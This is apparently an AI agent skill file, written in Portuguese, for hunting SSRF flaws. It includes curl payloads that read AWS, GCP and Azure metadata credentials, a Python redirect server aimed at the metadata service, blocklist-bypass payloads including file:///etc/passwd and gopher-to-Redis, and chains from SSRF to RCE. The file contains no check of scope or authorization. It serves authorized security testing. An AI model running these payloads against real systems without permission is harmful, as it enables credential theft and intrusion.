---
name: hunt-ssrf
description: "Caça a Server-Side Request Forgery: preview de links, webhooks, import de arquivos, PDF/screenshot generators, metadados de cloud e serviços internos. Use quando o servidor buscar URLs controladas pelo atacante."
---

# Caça a SSRF

Use quando o servidor buscar URLs controladas pelo atacante: preview de links, webhooks, import de arquivos, geração de PDF/screenshot, ou qualquer parâmetro que aceite URL.

## Alvos de maior valor

- Aplicações hospedadas em cloud (AWS, GCP, Azure).
- Kubernetes / orquestração.
- Ferramentas internas (CI/CD, Argo, Flyte).
- Link preview / unfurling.
- Import pipelines.
- Software self-hosted (GitHub Enterprise, GitLab).

## Sinais de superfície

### Padrões de URL

```
/api/*/preview
/api/*/fetch
/api/*/import
/api/*/webhook
/api/*/proxy
/api/*/render
/api/*/link
/api/*/screenshot
/api/*/export
?url=
?uri=
?endpoint=
?redirect=
?src=
?source=
?file=
?path=
?callback=
?image=
```

### Padrões em JS

```javascript
fetch(userInput)
axios.get(params.url)
url: req.body.url
src: params.source
href: query.endpoint
```

## Regra de ouro: OOB

Blind SSRF só é confirmado com **out-of-band callback** (interactsh, Burp Collaborator, canarytoken). Eco de URL na resposta NÃO é prova.

## Metodologia

1. Mapear todos os parâmetros que aceitam URL.
2. Configurar listener OOB.
3. Enviar callback URL como valor primeiro.
4. Testar metadados de cloud:
   - AWS: `http://169.254.169.254/latest/meta-data/`
   - GCP: `http://metadata.google.internal/computeMetadata/v1/`
   - Azure: `http://169.254.169.254/metadata/instance`
5. Testar localhost e portas internas comuns.
6. Testar redirect-based SSRF (servidor valida URL inicial mas segue 30x).
7. Testar contextos JavaScript (headless browsers, PDF renderers).
8. Enumerar rede interna via timing/erros.
9. Encadear: SSRF → serviço interno → RCE.

## Payloads

### OOB básico

```bash
curl -s "https://alvo/api/preview?url=https://SEU_ID.oast.pro"
curl -s -X POST https://alvo/api/fetch \
  -H "Content-Type: application/json" \
  -d '{"url":"https://SEU_ID.oast.pro"}'
```

### Metadados cloud

```bash
# AWS IMDSv1
curl "http://169.254.169.254/latest/meta-data/iam/security-credentials/"

# GCP
curl -H "Metadata-Flavor: Google" \
  "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"

# Azure
curl -H "Metadata: true" \
  "http://169.254.169.254/metadata/instance?api-version=2021-02-01"
```

### Internos comuns

```bash
http://127.0.0.1:8080/
http://127.0.0.1:6443/   # Kubernetes API
http://127.0.0.1:2379/   # etcd
http://127.0.0.1:9090/   # Prometheus
http://127.0.0.1:9200/   # Elasticsearch
http://127.0.0.1:6379/   # Redis
```

### Redirect bypass

```python
from http.server import HTTPServer, BaseHTTPRequestHandler
class Redirect(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(301)
        self.send_header('Location', 'http://169.254.169.254/latest/meta-data/')
        self.end_headers()
HTTPServer(('0.0.0.0', 8080), Redirect).serve_forever()
```

## Bypass de blocklist

```
http://[::1]/
http://[::ffff:127.0.0.1]/
http://2130706433/          # 127.0.0.1 decimal
http://0x7f000001/          # 127.0.0.1 hex
http://127.1/
http://localtest.me/
http://evil.com@127.0.0.1/
file:///etc/passwd
dict://127.0.0.1:6379/
gopher://127.0.0.1:6379/_INFO
```

## Validação

1. **O que o atacante faz?** Retorna resposta de rede interna, token IAM, ou confirma callback de IP interno.
2. **O que a vítima perde?** Credenciais cloud, dados de serviço interno, pivot para RCE.
3. **Reproduz em 10 minutos?** Endpoint live, callback confiável, passos claros.

## Cadeias

- SSRF → IMDSv1 → IAM role → Lambda invoke → RCE.
- SSRF → Gopher → Redis → cron → RCE.
- SSRF → Kubernetes API → secrets → cluster takeover.

## Relacionadas

- `hunt-rce` — SSRF para RCE via serviços internos.
- `hunt-cloud-misconfig` — credenciais cloud e buckets.
- `recon-osint-deep` — mapeamento de infraestrutura cloud.
